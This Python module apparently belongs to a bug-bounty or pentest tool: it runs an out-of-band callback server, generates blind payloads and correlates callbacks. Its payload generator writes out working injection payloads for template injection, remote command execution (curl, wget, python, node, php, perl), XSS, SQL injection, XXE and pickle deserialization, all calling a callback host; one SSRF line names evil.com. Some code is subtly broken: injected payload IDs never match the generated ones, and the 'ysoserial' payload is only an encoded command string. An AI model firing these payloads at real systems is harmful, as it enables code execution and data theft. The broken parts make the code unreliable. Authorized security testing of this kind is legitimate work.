"""OOB (Out-of-Band) Detection Infrastructure."""

from __future__ import annotations

import base64
import hashlib
import json
import random
import secrets
import string
import threading
import time
from dataclasses import dataclass, field
from datetime import UTC, datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlparse

from ..core.db import Database


def _now() -> str:
    return datetime.now(UTC).isoformat()


def _random_id(length: int = 12) -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(length))


def _generate_token() -> str:
    return secrets.token_urlsafe(16)


@dataclass
class OOBInteraction:
    """A single OOB interaction/callback."""
    id: str
    interaction_type: str  # http, dns, ftp, smtp, etc.
    timestamp: str
    source_ip: str
    headers: dict[str, str]
    query_params: dict[str, list[str]]
    body: str
    payload_id: str | None = None
    raw_request: str = ""


@dataclass
class InjectedPayload:
    """A payload that was injected during testing."""
    id: str
    payload_type: str  # ssti, xss, ssrf, xxe, rce, etc.
    target_url: str
    parameter: str
    payload: str
    expected_callback: str
    injected_at: str
    context: dict = field(default_factory=dict)


class OOBServer:
    """HTTP server for receiving OOB callbacks."""

    def __init__(self, host: str = "0.0.0.0", port: int = 8080, db: Database | None = None):
        self.host = host
        self.port = port
        self.db = db
        self.interactions: list[OOBInteraction] = []
        self._lock = threading.Lock()
        self._server: HTTPServer | None = None
        self._thread: threading.Thread | None = None
        self._running = False

    def _make_handler(self):
        """Create request handler with access to this server instance."""
        server = self

        class CallbackHandler(BaseHTTPRequestHandler):
            def log_message(self, format, *args):
                pass  # Suppress default logging

            def do_GET(self):
                self._handle_request("GET")

            def do_POST(self):
                self._handle_request("POST")

            def do_PUT(self):
                self._handle_request("PUT")

            def do_DELETE(self):
                self._handle_request("DELETE")

            def do_HEAD(self):
                self._handle_request("HEAD")

            def _handle_request(self, method: str):
                # Parse request
                parsed = urlparse(self.path)
                query_params = parse_qs(parsed.query)

                # Read body
                content_length = int(self.headers.get("Content-Length", 0))
                body = ""
                if content_length > 0:
                    body = self.rfile.read(content_length).decode("utf-8", errors="replace")

                # Extract payload ID from query or body
                payload_id = None
                for key in ["id", "token", "callback_id", "cid"]:
                    if key in query_params:
                        payload_id = query_params[key][0]
                        break

                if not payload_id and body:
                    try:
                        data = json.loads(body)
                        for key in ["id", "token", "callback_id", "cid"]:
                            if key in data:
                                payload_id = data[key]
                                break
                    except json.JSONDecodeError:
                        pass

                # Create interaction
                interaction = OOBInteraction(
                    id=_generate_token(),
                    interaction_type="http",
                    timestamp=_now(),
                    source_ip=self.client_address[0],
                    headers=dict(self.headers),
                    query_params=query_params,
                    body=body,
                    payload_id=payload_id,
                    raw_request=f"{method} {self.path} HTTP/1.1\n" + "\n".join(f"{k}: {v}" for k, v in self.headers.items()) + f"\n\n{body}",
                )

                # Store interaction
                with server._lock:
                    server.interactions.append(interaction)
                    if server.db:
                        server._store_interaction(interaction)

                # Respond
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({
                    "status": "ok",
                    "interaction_id": interaction.id,
                }).encode())

        return CallbackHandler

    def _store_interaction(self, interaction: OOBInteraction):
        """Store interaction in database."""
        with self.db.session() as s:
            from ..core.db import OOBCallback as CallbackModel
            row = CallbackModel(
                server_id=1,  # Would be actual server ID
                interaction_id=interaction.id,
                interaction_type=interaction.interaction_type,
                source_ip=interaction.source_ip,
                headers=json.dumps(interaction.headers),
                query_params=json.dumps(interaction.query_params),
                body=interaction.body,
                payload_id=interaction.payload_id,
                raw_request=interaction.raw_request,
                received_at=interaction.timestamp,
            )
            s.add(row)
            s.commit()

    def start(self):
        """Start the OOB server."""
        if self._running:
            return

        handler = self._make_handler()
        self._server = HTTPServer((self.host, self.port), handler)
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        self._running = True

        # Wait for server to start
        time.sleep(0.5)

    def stop(self):
        """Stop the OOB server."""
        if self._server:
            self._server.shutdown()
            self._server.server_close()
        if self._thread:
            self._thread.join(timeout=5)
        self._running = False

    def get_interactions(self, payload_id: str | None = None,
                         since: str | None = None) -> list[OOBInteraction]:
        """Get recorded interactions."""
        with self._lock:
            results = list(self.interactions)

        if payload_id:
            results = [i for i in results if i.payload_id == payload_id]
        if since:
            results = [i for i in results if i.timestamp >= since]

        return results

    def clear_interactions(self):
        """Clear recorded interactions."""
        with self._lock:
            self.interactions.clear()


class BlindPayloadGenerator:
    """Generate blind payloads with unique identifiers for OOB detection."""

    def __init__(self, callback_domain: str, callback_port: int | None = None):
        self.callback_domain = callback_domain
        self.callback_port = callback_port
        self.base_url = f"http://{callback_domain}"
        if callback_port and callback_port != 80:
            self.base_url += f":{callback_port}"

    def _make_callback_url(self, payload_id: str, path: str = "/") -> str:
        return f"{self.base_url}{path}?id={payload_id}"

    def generate_ssti_payloads(self, payload_id: str) -> list[dict]:
        """Generate SSTI payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/ssti")
        return [
            {"name": "jinja2_basic", "payload": f"{{{{request.application.__globals__.__builtins__.__import__('os').popen('curl {callback}').read()}}}}", "context": "template"},
            {"name": "jinja2_config", "payload": f"{{{{config.__class__.__init__.__globals__['os'].popen('curl {callback}').read()}}}}", "context": "template"},
            {"name": "twig", "payload": f"{{{{_self.env.registerUndefinedFilterCallback('exec')}}{{{{_self.env.getFilter('curl {callback}')}}}}}", "context": "template"},
            {"name": "freemarker", "payload": f"<#assign ex=\"freemarker.template.utility.Execute\"?new()>${{ex(\"curl {callback}\")}}", "context": "template"},
            {"name": "velocity", "payload": f"#set($x=$rt.getRuntime().exec('curl {callback}'))", "context": "template"},
        ]

    def generate_ssrf_payloads(self, payload_id: str) -> list[dict]:
        """Generate SSRF payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/ssrf")
        return [
            {"name": "basic", "payload": callback, "context": "url"},
            {"name": "localhost_bypass", "payload": f"http://localhost@{callback}", "context": "url"},
            {"name": "ipv6_localhost", "payload": f"http://[::1]@{callback}", "context": "url"},
            {"name": "redirect", "payload": f"http://example.com@evil.com/{callback}", "context": "url"},
            {"name": "dns_rebinding", "payload": f"http://{payload_id}.{self.callback_domain}{callback}", "context": "url"},
        ]

    def generate_xxe_payloads(self, payload_id: str) -> list[dict]:
        """Generate XXE payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/xxe")
        dtd_url = f"http://{self.callback_domain}/evil.dtd"
        return [
            {"name": "basic_oob", "payload": f"""<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{callback}">]><foo>&xxe;</foo>""", "context": "xml"},
            {"name": "parameter_entity", "payload": f"""<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{dtd_url}">%xxe;]><foo/ >""", "context": "xml"},
            {"name": "ftp_exfil", "payload": f"""<!DOCTYPE foo [<!ENTITY xxe SYSTEM "ftp://{self.callback_domain}/">]><foo>&xxe;</foo>""", "context": "xml"},
        ]

    def generate_rce_payloads(self, payload_id: str) -> list[dict]:
        """Generate RCE payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/rce")
        return [
            {"name": "bash_curl", "payload": f"curl {callback}", "context": "shell"},
            {"name": "bash_wget", "payload": f"wget {callback}", "context": "shell"},
            {"name": "python_requests", "payload": f"python3 -c \"import requests; requests.get('{callback}')\"", "context": "shell"},
            {"name": "node_fetch", "payload": f"node -e \"require('http').get('{callback}')\"", "context": "shell"},
            {"name": "php_file_get", "payload": f"php -r \"file_get_contents('{callback}');\"", "context": "shell"},
            {"name": "perl_lwp", "payload": f"perl -MLWP::Simple -e \"get('{callback}')\"", "context": "shell"},
        ]

    def generate_xss_payloads(self, payload_id: str) -> list[dict]:
        """Generate XSS payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/xss")
        return [
            {"name": "img_onerror", "payload": f"<img src=x onerror=fetch('{callback}')>", "context": "html"},
            {"name": "svg_onload", "payload": f"<svg onload=fetch('{callback}')>", "context": "html"},
            {"name": "script_fetch", "payload": f"<script>fetch('{callback}')</script>", "context": "html"},
            {"name": "dom_based", "payload": f"javascript:fetch('{callback}')", "context": "url"},
        ]

    def generate_sqli_payloads(self, payload_id: str) -> list[dict]:
        """Generate SQLi payloads with OOB callbacks (time-based/boolean)."""
        callback = self._make_callback_url(payload_id, "/sqli")
        return [
            {"name": "mssql_xp_dirtree", "payload": f"'; EXEC master..xp_dirtree '{callback}';--", "context": "sql"},
            {"name": "mysql_load_file", "payload": f"' UNION SELECT LOAD_FILE('{callback}')--", "context": "sql"},
            {"name": "postgres_dblink", "payload": f"'; SELECT dblink_connect('host={self.callback_domain} dbname=postgres');--", "context": "sql"},
            {"name": "oracle_utl_http", "payload": f"'; SELECT UTL_HTTP.REQUEST('{callback}') FROM DUAL;--", "context": "sql"},
        ]

    def generate_deserialization_payloads(self, payload_id: str) -> list[dict]:
        """Generate deserialization payloads with OOB callbacks (ysoserial-style)."""
        callback = self._make_callback_url(payload_id, "/deserial")
        return [
            {"name": "java_url_dns", "payload": base64.b64encode(f"java -jar ysoserial.jar URLDNS {callback}".encode()).decode(), "context": "java_serialized"},
            {"name": "php_phar", "payload": f"phar://{callback}/test", "context": "php_phar"},
            {"name": "python_pickle", "payload": f"cos\nsystem\n(S'curl {callback}'\ntR.", "context": "python_pickle"},
        ]

    def generate_all(self, payload_id: str | None = None) -> dict[str, list[dict]]:
        """Generate all payload types for a given ID."""
        if not payload_id:
            payload_id = _random_id()

        return {
            "ssti": self.generate_ssti_payloads(payload_id),
            "ssrf": self.generate_ssrf_payloads(payload_id),
            "xxe": self.generate_xxe_payloads(payload_id),
            "rce": self.generate_rce_payloads(payload_id),
            "xss": self.generate_xss_payloads(payload_id),
            "sqli": self.generate_sqli_payloads(payload_id),
            "deserialization": self.generate_deserialization_payloads(payload_id),
        }


class CorrelationEngine:
    """Correlate OOB interactions with injected payloads."""

    def __init__(self, db: Database | None = None):
        self.db = db
        self.injected_payloads: dict[str, InjectedPayload] = {}

    def register_payload(self, payload: InjectedPayload):
        """Register an injected payload for correlation."""
        self.injected_payloads[payload.id] = payload

    def register_payloads(self, payloads: list[InjectedPayload]):
        """Register multiple payloads."""
        for p in payloads:
            self.register_payload(p)

    def correlate(self, interactions: list[OOBInteraction]) -> list[dict]:
        """Correlate interactions with registered payloads."""
        results = []

        for interaction in interactions:
            if not interaction.payload_id:
                results.append({
                    "interaction": interaction,
                    "matched": False,
                    "reason": "no_payload_id",
                })
                continue

            payload = self.injected_payloads.get(interaction.payload_id)
            if not payload:
                results.append({
                    "interaction": interaction,
                    "matched": False,
                    "reason": "unknown_payload_id",
                })
                continue

            results.append({
                "interaction": interaction,
                "matched": True,
                "payload": payload,
                "correlation": {
                    "type": payload.payload_type,
                    "target": payload.target_url,
                    "parameter": payload.parameter,
                    "injected_at": payload.injected_at,
                    "received_at": interaction.timestamp,
                    "latency_seconds": self._calc_latency(payload.injected_at, interaction.timestamp),
                },
            })

        return results

    def _calc_latency(self, injected: str, received: str) -> float:
        """Calculate latency between injection and callback."""
        try:
            from dateutil import parser
            t1 = parser.isoparse(injected)
            t2 = parser.isoparse(received)
            return (t2 - t1).total_seconds()
        except Exception:
            return 0.0

    def get_unmatched_interactions(self, interactions: list[OOBInteraction]) -> list[OOBInteraction]:
        """Get interactions that didn't match any registered payload."""
        return [i for i in interactions if not i.payload_id or i.payload_id not in self.injected_payloads]

    def get_matched_payloads(self, interactions: list[OOBInteraction]) -> list[InjectedPayload]:
        """Get payloads that received callbacks."""
        payload_ids = {i.payload_id for i in interactions if i.payload_id}
        return [self.injected_payloads[pid] for pid in payload_ids if pid in self.injected_payloads]


class OOBManager:
    """High-level manager for OOB detection operations."""

    def __init__(self, db: Database, program_id: int,
                 callback_domain: str, callback_port: int | None = None):
        self.db = db
        self.program_id = program_id
        self.server = OOBServer(db=db)
        self.generator = BlindPayloadGenerator(callback_domain, callback_port)
        self.correlator = CorrelationEngine(db)

    def start_server(self, host: str = "0.0.0.0", port: int = 8080):
        """Start the OOB callback server."""
        self.server.host = host
        self.server.port = port
        self.server.start()

    def stop_server(self):
        """Stop the OOB callback server."""
        self.server.stop()

    def inject_payload(self, target_url: str, parameter: str,
                       payload_type: str, payload: str,
                       context: dict | None = None) -> InjectedPayload:
        """Record an injected payload."""
        payload_id = _random_id()
        injected = InjectedPayload(
            id=payload_id,
            payload_type=payload_type,
            target_url=target_url,
            parameter=parameter,
            payload=payload,
            expected_callback=self.generator._make_callback_url(payload_id),
            injected_at=_now(),
            context=context or {},
        )
        self.correlator.register_payload(injected)
        return injected

    def inject_payloads_for_target(self, target_url: str, parameter: str,
                                   payload_types: list[str] | None = None) -> list[InjectedPayload]:
        """Generate and inject multiple payloads for a target."""
        if not payload_types:
            payload_types = ["ssti", "ssrf", "xxe", "rce", "xss", "sqli", "deserialization"]

        all_payloads = self.generator.generate_all()
        injected = []

        for ptype in payload_types:
            if ptype not in all_payloads:
                continue
            for p in all_payloads[ptype]:
                injected.append(self.inject_payload(
                    target_url, parameter, ptype, p["payload"],
                    context={"name": p["name"], "original_context": p["context"]}
                ))

        return injected

    def check_callbacks(self, payload_id: str | None = None) -> list[dict]:
        """Check for callbacks and correlate."""
        interactions = self.server.get_interactions(payload_id)
        return self.correlator.correlate(interactions)

    def get_results(self) -> dict:
        """Get summary of OOB detection results."""
        interactions = self.server.get_interactions()
        correlations = self.correlator.correlate(interactions)

        matched = [c for c in correlations if c["matched"]]
        unmatched = [c for c in correlations if not c["matched"]]

        return {
            "total_interactions": len(interactions),
            "matched_callbacks": len(matched),
            "unmatched_callbacks": len(unmatched),
            "vulnerable_payloads": len(self.correlator.get_matched_payloads(interactions)),
            "details": correlations,
        }